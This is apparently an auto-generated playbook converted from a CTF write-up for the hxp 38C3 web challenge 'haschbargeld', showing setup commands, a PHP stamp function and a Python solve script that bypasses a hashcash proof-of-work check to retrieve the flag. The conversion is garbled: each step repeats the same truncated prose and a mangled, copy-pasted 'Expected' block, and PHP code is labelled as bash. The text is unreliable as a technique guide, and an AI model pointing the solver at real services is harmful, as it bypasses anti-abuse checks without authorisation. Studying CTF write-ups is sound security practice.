---
id: challenge-haschbargeld-6615d8
name: haschbargeld
description: Solved by: @siunam Contributor: @ozetta 123 solves / 76 points Author: @yyyyyyy Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: web
triggers: [haschbargeld, general, hxp 38 c 3 ctf]
tools: [burpsuite, python, strings, file, hashcat, git, docker]
artifacts: [.xz, .yml, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-b388314c2d52
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# haschbargeld

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-b388314c2d52.json` (`TECH-66568328DFAEA15A`)
**Source validation:** `imported`

## When to use

- haschbargeld
- general
- Hxp 38 C 3 CTF

## Steps

### 1. Enumeration

Index page: When we go to the index page, we are met with an alert box: "we got the setup timed out!" Hmm... No idea what that is. After clicking off the alert box, we can see that this page has 2 input boxes, a element, and a "Go!" button: Let's try to submit some random stuff: Burp Suite HTTP history: When we clicked the "Go!" button, it'll send a POST request to /post_comment.php with parameter hc_stamp, hc_contract, hc_collision, username, comment, and timeout. Again, no idea what it does. L

```bash
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld)-[2024.12.30|19:44:10(HKT)]
└> file haschbargeld-b96b408667d332b4.tar.xz
haschbargeld-b96b408667d332b4.tar.xz: XZ compressed data, checksum CRC64
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld)-[2024.12.30|19:44:11(HKT)]
└> tar xvf haschbargeld-b96b408667d332b4.tar.xz
haschbargeld/
haschbargeld/Dockerfile
haschbargeld/compose.yml
haschbargeld/flag.txt
haschbargeld/setup.sh
```

**Expected:** [...] RUN /setup.sh && rm /setup.sh ... [...] cat >/etc/nginx/sites-enabled/default cd haschbargeld ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:19:15(HKT)] └> docker compose up --build -d [...] ... ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:20:21(HKT)] └> ls -lah hashcash-js total 8.0K drwxr-xr-x 2 root root 4.0K Dec 30 20:14 . drwx------ 3 siunam siunam 4.0K Dec 30 20:08 .. ... root@bbacbab00062:/# cat >/etc/nginx/

### 2. Enumeration (command 2)

Index page: When we go to the index page, we are met with an alert box: "we got the setup timed out!" Hmm... No idea what that is. After clicking off the alert box, we can see that this page has 2 input boxes, a element, and a "Go!" button: Let's try to submit some random stuff: Burp Suite HTTP history: When we clicked the "Go!" button, it'll send a POST request to /post_comment.php with parameter hc_stamp, hc_contract, hc_collision, username, comment, and timeout. Again, no idea what it does. L

```bash
cd /var/www/html
[...]
git init .
git remote add origin 'https://github.com/007/hashcash-js.git'
git fetch origin d967644776e91e37dc45978e801bbf1cddbaaf1c
git checkout d967644776e91e37dc45978e801bbf1cddbaaf1c
```

**Expected:** [...] RUN /setup.sh && rm /setup.sh ... [...] cat >/etc/nginx/sites-enabled/default cd haschbargeld ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:19:15(HKT)] └> docker compose up --build -d [...] ... ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:20:21(HKT)] └> ls -lah hashcash-js total 8.0K drwxr-xr-x 2 root root 4.0K Dec 30 20:14 . drwx------ 3 siunam siunam 4.0K Dec 30 20:08 .. ... root@bbacbab00062:/# cat >/etc/nginx/

### 3. Enumeration (command 3)

Index page: When we go to the index page, we are met with an alert box: "we got the setup timed out!" Hmm... No idea what that is. After clicking off the alert box, we can see that this page has 2 input boxes, a element, and a "Go!" button: Let's try to submit some random stuff: Burp Suite HTTP history: When we clicked the "Go!" button, it'll send a POST request to /post_comment.php with parameter hc_stamp, hc_contract, hc_collision, username, comment, and timeout. Again, no idea what it does. L

```bash
sed -i "s!ThIsIsAtEsT!$(md5sum /flag.txt)!" hc_config.php
sed -i s/12/31/ hc_config.php
sed -i s/60/1/ hashcash.php
```

**Expected:** [...] RUN /setup.sh && rm /setup.sh ... [...] cat >/etc/nginx/sites-enabled/default cd haschbargeld ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:19:15(HKT)] └> docker compose up --build -d [...] ... ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld/haschbargeld)-[2024.12.30|20:20:21(HKT)] └> ls -lah hashcash-js total 8.0K drwxr-xr-x 2 root root 4.0K Dec 30 20:14 . drwx------ 3 siunam siunam 4.0K Dec 30 20:08 .. ... root@bbacbab00062:/# cat >/etc/nginx/

### 4. Exploitation

Armed with the above information, as long as we have a valid, not expired stamp, we can get the flag! How do we get a valid stamp? Well, makecomment.php will generate one for us: So, to get the flag, we need to: 1. Get a valid stamp in makecomment.php 2. Send POST parameter hc_stamp=, hc_contract=31, and hc_collision= To automate the above steps, I have written the following Python solve script: solve.py Flag: <REDACTED_FLAG>

```bash
// generate a stamp
function hc_CreateStamp()
{
    global $hc_salt, $hc_contract, $hc_maxcoll;
    $ip = $_SERVER['REMOTE_ADDR'];
    $now = intval(time() / 1);

    // create stamp
    // stamp = hash of time (in minutes) . user ip . salt value
    $stamp = hc_HashFunc($now . $ip . $hc_salt);

    //embed stamp in page
    echo "\n";
    echo "\n";
    echo "\n";
}
```

**Expected:** [...] ... ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld)-[2024.12.30|21:43:50(HKT)] └> python3 solve.py [+] Valid stamp: 150f8cff [+] <REDACTED_FLAG>

### 5. Exploitation (command 2)

Armed with the above information, as long as we have a valid, not expired stamp, we can get the flag! How do we get a valid stamp? Well, makecomment.php will generate one for us: So, to get the flag, we need to: 1. Get a valid stamp in makecomment.php 2. Send POST parameter hc_stamp=, hc_contract=31, and hc_collision= To automate the above steps, I have written the following Python solve script: solve.py Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
from bs4 import BeautifulSoup

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.GET_FLAG_ENDPOINT = f'{self.baseUrl}/post_comment.php'

    def getStamp(self):
        soup = BeautifulSoup(requests.get(self.baseUrl).text, 'html.parser')
        stamp = soup.find('input', attrs={ 'id': 'hc_stamp' }).attrs['value']
        return stamp

    def getFlag(self, stamp):
        data = {
            'hc_stamp': stamp,
            'hc_contract': '31',
            'hc_collision': ''
        }
        responseText = requests.post(self.GET_FLAG_ENDPOINT, data=data).text
        flag = responseText.split()[-1]
        return flag

    def solve(self):
        stamp = self.getStamp()
        print(f'[+] Valid stamp: {stamp}')

        flag = self.getFlag(stamp)
        print(f'[+] {flag}')

if __name__ == '__main__':
    # baseUrl = 'http://localhost:30788' # for local testing
    baseUrl = 'http://{target_ip}:30788'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** [...] ... ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/haschbargeld)-[2024.12.30|21:43:50(HKT)] └> python3 solve.py [+] Valid stamp: 150f8cff [+] <REDACTED_FLAG>

## Placeholders to review

`HKT`, `CRC64`, `REMOTE_ADDR`, `GET_FLAG_ENDPOINT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
